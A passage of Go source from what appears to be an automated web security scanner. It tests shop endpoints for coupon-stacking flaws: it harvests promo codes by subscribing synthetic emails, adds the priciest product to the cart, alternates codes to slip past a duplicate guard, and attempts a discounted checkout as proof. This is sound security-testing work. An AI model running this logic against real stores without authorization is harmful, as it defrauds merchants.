		fields[codeField] = code
		raw, _ := json.Marshal(fields)
		return raw
	}

	var firstSnap, lastSnap monetarySnapshot
	var lastRaw string
	accepted := 0
	for round := 0; round < maxAlternatingRounds; round++ {
		if ctx.Err() != nil {
			break
		}
		code := codes[round%2]
		if onAttempt != nil {
			onAttempt(fmt.Sprintf("alternating-stack round %d: applying code %s to %s (testing whether a same-code-only duplicate guard can be bypassed by alternating between known codes)", round+1, code, fullURL))
		}
		status, body, raw, derr := doJSON(ctx, client, method, fullURL, buildBody(code))
		if derr != nil {
			break
		}
		if looksRejected(status, body) {
			if onAttempt != nil {
				onAttempt(fmt.Sprintf("round %d (code %s) was rejected: status=%d body=%s -- alternating did not bypass the guard here", round+1, code, status, truncateForLog(body)))
			}
			break
		}
		accepted++
		snap := extractMonetarySnapshot([]byte(body))
		if round == 0 {
			firstSnap = snap
		}
		lastSnap = snap
		lastRaw = raw
	}

	if accepted < 3 {
		return nil
	}

	var evidenceParts []string
	for name, v1 := range firstSnap.cost {
		if v2, ok := lastSnap.cost[name]; ok && v2 < v1 {
			evidenceParts = append(evidenceParts, fmt.Sprintf("%q dropped from %v to %v across %d alternating applications", name, v1, v2, accepted))
		}
	}
	for name, v1 := range firstSnap.benefit {
		if v2, ok := lastSnap.benefit[name]; ok && v2 > v1 {
			evidenceParts = append(evidenceParts, fmt.Sprintf("%q increased from %v to %v across %d alternating applications", name, v1, v2, accepted))
		}
	}
	if len(evidenceParts) == 0 {
		return nil
	}

	evidence := strings.Join(evidenceParts, "; ")
	description := fmt.Sprintf(
		"Alternating between %d different known codes (%s) and resubmitting each one again after the other -- %d applications total, none rejected -- produced a measurably different, more-favorable-to-the-attacker result each time: %s. "+
			"This means the endpoint's duplicate-code guard only blocks reapplying the SAME code TWICE IN A ROW, but never actually tracks which codes are already active on the session overall -- an attacker can alternate between any 2+ legitimate codes to stack the discount indefinitely, potentially reaching a 100%% discount / free checkout (CWE-840 Business Logic Errors, OWASP WSTG-BUSL-01). Verify the full monetary impact manually, and confirm the fix rejects ANY code already present in the session's active promotions, not just the single most-recently-applied one.",
		len(codes), strings.Join(codes, ", "), accepted, evidence,
	)

	for name, v2 := range lastSnap.cost {
		if v2 > 0 {
			continue
		}
		if onAttempt != nil {
			onAttempt(fmt.Sprintf("%q reached %v via alternating stacking -- attempting to complete checkout to capture final proof", name, v2))
		}
		if proof, ok := attemptCheckout(ctx, client, baseURL, eps, onAttempt); ok {
			description += " Checkout was then completed to confirm full exploitability: " + proof + "."
			evidence += "; checkout completed: " + proof
		}
		break
	}

	return []Finding{{
		Title:       "Coupon/promo/voucher codes can be stacked by alternating between them to bypass a same-code-only duplicate guard",
		Severity:    SeverityHigh,
		Exploited:   true,
		Description: description,
		Evidence:    evidence,
		URL:         fullURL,
		RawRequest:  lastRaw,
	}}
}

// Test is the per-host orchestrator: it actively probes a bounded
// number of newsletter/signup-shaped endpoints among eps to harvest
// further codes, merges those with knownCodes (whatever MineAdvertisedCodes
// already found on crawled pages), then tries every discovered code
// against every candidate "apply" endpoint. pages is the host's own
// full list of discovered page URLs (plain strings, the same list
// formchecks' own coverage log already reports a count of) -- see the
// product-list-discovery step's own doc comment for why a bare GET
// endpoint with no params needs this SEPARATE source from eps.
func Test(ctx context.Context, client *http.Client, baseURL string, eps []apischema.Endpoint, pages []string, knownCodes []string, onAttempt func(string)) []Finding {
	// codeList is built and iterated in DISCOVERY order, not via a bare
	// map -- found live (2026-10-19): building this from `for c := range
	// aMap` let Go's randomized map iteration order decide which codes
	// survived maxCodesPerEndpoint's cap, so the one REAL code could be
	// (and, confirmed live, sometimes was) silently dropped behind
	// several noise candidates on an unlucky run, making the whole check
	// flaky rather than deterministic.
	var codeList []string
	seenCode := map[string]bool{}
	addCode := func(c string) {
		if c == "" || seenCode[c] {
			return
		}
		seenCode[c] = true
		codeList = append(codeList, c)
	}
	for _, c := range knownCodes {
		addCode(c)
	}

	probed := 0
	for _, ep := range eps {
		if probed >= maxNewsletterProbes {
			break
		}
		if ctx.Err() != nil {
			break
		}
		emailField, ok := IsNewsletterShapedEndpoint(ep)
		if !ok {
			continue
		}
		probed++
		fullURL, err := apischema.ResolveURL(baseURL, ep)
		if err != nil {
			continue
		}
		_, _, _, baselineBody := apischema.BaselineParams(ep)
		fields := make(map[string]string, len(baselineBody)+1)
		for k, v := range baselineBody {
			fields[k] = v
		}
		fields[emailField] = freshSyntheticEmail()
		raw, jerr := json.Marshal(fields)
		if jerr != nil {
			continue
		}
		if onAttempt != nil {
			onAttempt("subscribing a fresh synthetic email to " + fullURL + " to see if it returns a promo/coupon code")
		}
		method := strings.ToUpper(strings.TrimSpace(ep.Method))
		status, body, _, err := doJSON(ctx, client, method, fullURL, raw)
		if err != nil || status < 200 || status >= 300 {
			continue
		}
		if code, ok := HarvestCode([]byte(body)); ok {
			isNew := !seenCode[code]
			addCode(code)
			if isNew && onAttempt != nil {
				onAttempt("harvested a real code from " + fullURL + "'s own response: " + code)
			}
		}
	}

	if len(codeList) == 0 {
		return nil
	}

	// Found live (2026-10-21, the real Intigriti "Halloween Store"
	// challenge): the FIRST product this package happened to add to the
	// cart (whichever one the crawl's own captured example body
	// preserved) was an ordinary low-price item, and the real coupon
	// endpoint rejected every application against it with
	// {"error":"coupon_restricted","message":"Promotions are reserved
	// for The Midnight Collection."} -- a real, generic business-logic
	// shape (a promo restricted to one specific product), not a bug in
	// the duplicate-application logic at all. Rather than hardcode that
	// one product's name/ID, generically prefer the HIGHEST-PRICED
	// product from any real "list every product" endpoint this host's
	// own crawl discovered (IsCandidateProductListEndpoint) -- a
	// promotion being restricted to, or most impactful against, the
	// single most expensive/flagship item is the overwhelmingly common
	// real-world shape (confirmed exactly here: of 6 real products
	// ranging 890-1490, the one the coupon required was priced 66600).
	// Best-effort: no product-list endpoint found, or the call itself
	// failing, just falls back to whatever product the ordinary
	// baseline example already carries -- never fatal.
	// Candidate product-list URLs come from TWO separate sources, not
	// just eps: a bare GET endpoint with no params/body fields (exactly
	// this shape -- "list every product", no query string at all) is
	// deliberately NEVER added to apiEndpoints/eps by scan.go's own
	// JS-mining step (its own comment there: "already covered via
	// hostPages' normal GET page battery") -- real, confirmed live
	// (2026-10-21): /api/products was genuinely discovered and tested by
	// OTHER page-content checks (headerxss) via the host's plain page
	// list, yet invisible to this package entirely when it only ever
	// looked at eps, silently producing zero product candidates every
	// time. pages (the same flat page-URL list formchecks' own coverage
	// log already counts) is the other, needed source.
	var productListCandidates []string
	seenProductListURL := map[string]bool{}
	addProductListCandidate := func(u string) {
		if u == "" || seenProductListURL[u] {
			return
		}
		seenProductListURL[u] = true
		productListCandidates = append(productListCandidates, u)
	}
	for _, ep := range eps {
		if !IsCandidateProductListEndpoint(ep) {
			continue
		}
		if fullURL, err := apischema.ResolveURL(baseURL, ep); err == nil {
			addProductListCandidate(fullURL)
		}
	}
	for _, pageURL := range pages {
		if u, err := url.Parse(pageURL); err == nil && !excludedPathRe.MatchString(u.Path) && productListPathContextRe.MatchString(u.Path) {
			addProductListCandidate(pageURL)
		}
	}

	highestPricedProductID := ""
	for i, candidateURL := range productListCandidates {
		if i >= maxProductListCandidates {
			break
		}
		if ctx.Err() != nil {
			break
		}
		if onAttempt != nil {
			onAttempt("listing every real product via " + candidateURL + " to find which one a coupon/promo restriction might apply to")
		}
		status, body, _, derr := doJSON(ctx, client, http.MethodGet, candidateURL, nil)
		if derr != nil || status < 200 || status >= 300 {
			continue
		}
		if id, ok := extractHighestPricedProductID([]byte(body)); ok {
			highestPricedProductID = id
			if onAttempt != nil {
				onAttempt("found " + id + " as the highest-priced real product -- preferring it for cart population")
			}
			break
		}
	}

	// Populate a non-empty cart before testing ANY apply endpoint -- see
	// IsCandidateCartItemEndpoint's own doc comment for why this is
	// needed at all. Best-effort: calling nothing, or the call itself
	// failing, isn't fatal -- TestReapplication's own looksRejected
	// guard already fails safe (no false finding) either way, this just
	// widens how often a real test actually gets to run at all. Only
	// the FIRST matching endpoint is called once -- this only needs to
	// get ONE real item into the cart, not exhaustively populate it.
	for _, ep := range eps {
		if ctx.Err() != nil {
			break
		}
		if !IsCandidateCartItemEndpoint(ep) {
			continue
		}
		fullURL, err := apischema.ResolveURL(baseURL, ep)
		if err != nil {
			continue
		}
		_, _, _, baselineBody := apischema.BaselineParams(ep)
		if highestPricedProductID != "" {
			for name := range baselineBody {
				if cartItemFieldNameRe.MatchString(name) {
					baselineBody[name] = highestPricedProductID
				}
			}
		}
		raw, jerr := json.Marshal(baselineBody)
		if jerr != nil {
			continue
		}
		if onAttempt != nil {
			onAttempt("adding a real item to the cart via " + fullURL + " so a coupon/promo endpoint requiring a non-empty cart can actually be tested")
		}
		method := strings.ToUpper(strings.TrimSpace(ep.Method))
		cartStatus, cartBody, _, cartErr := doJSON(ctx, client, method, fullURL, raw)
		if onAttempt != nil {
			if cartErr != nil {
				onAttempt("adding the cart item failed outright: " + cartErr.Error())
			} else {
				onAttempt(fmt.Sprintf("cart-item response: status=%d body=%s", cartStatus, truncateForLog(cartBody)))
			}
		}
		break
	}

	var out []Finding
	testedEndpoints := 0
	for _, ep := range eps {
		if testedEndpoints >= maxApplyEndpoints {
			break
		}
		codeField, ok := IsCandidateApplyEndpoint(ep)
		if !ok {
			continue
		}
		testedEndpoints++
		triedCodes := 0
		foundOnThisEndpoint := false
		for _, code := range codeList {
			if triedCodes >= maxCodesPerEndpoint {
				break
			}
			if ctx.Err() != nil {
				return out
			}
			triedCodes++
			findings := TestReapplication(ctx, client, baseURL, ep, codeField, code, eps, onAttempt)
			if len(findings) > 0 {
				out = append(out, findings...)
				foundOnThisEndpoint = true
				break // one result per endpoint is enough -- avoid duplicate noise from trying further codes against an already-flagged (or already-confirmed-safe-for-this-code) endpoint
			}
		}
		// The same-code-twice probe above found nothing -- doesn't mean
		// this endpoint is safe, only that ITS guard isn't that naive.
		// See TestAlternatingReapplication's own doc comment: a guard
		// that blocks "the same code twice in a row" but never tracks
		// which codes are already active overall is a DIFFERENT, real
		// bug, only reachable by alternating between 2+ known codes --
		// found live (2026-10-20) on exactly the target this package's
		// own doc comment was written about.
		if !foundOnThisEndpoint && len(codeList) >= 2 && ctx.Err() == nil {
			if altFindings := TestAlternatingReapplication(ctx, client, baseURL, ep, codeField, codeList, eps, onAttempt); len(altFindings) > 0 {
				out = append(out, altFindings...)
			}
		}
	}
	return out
}
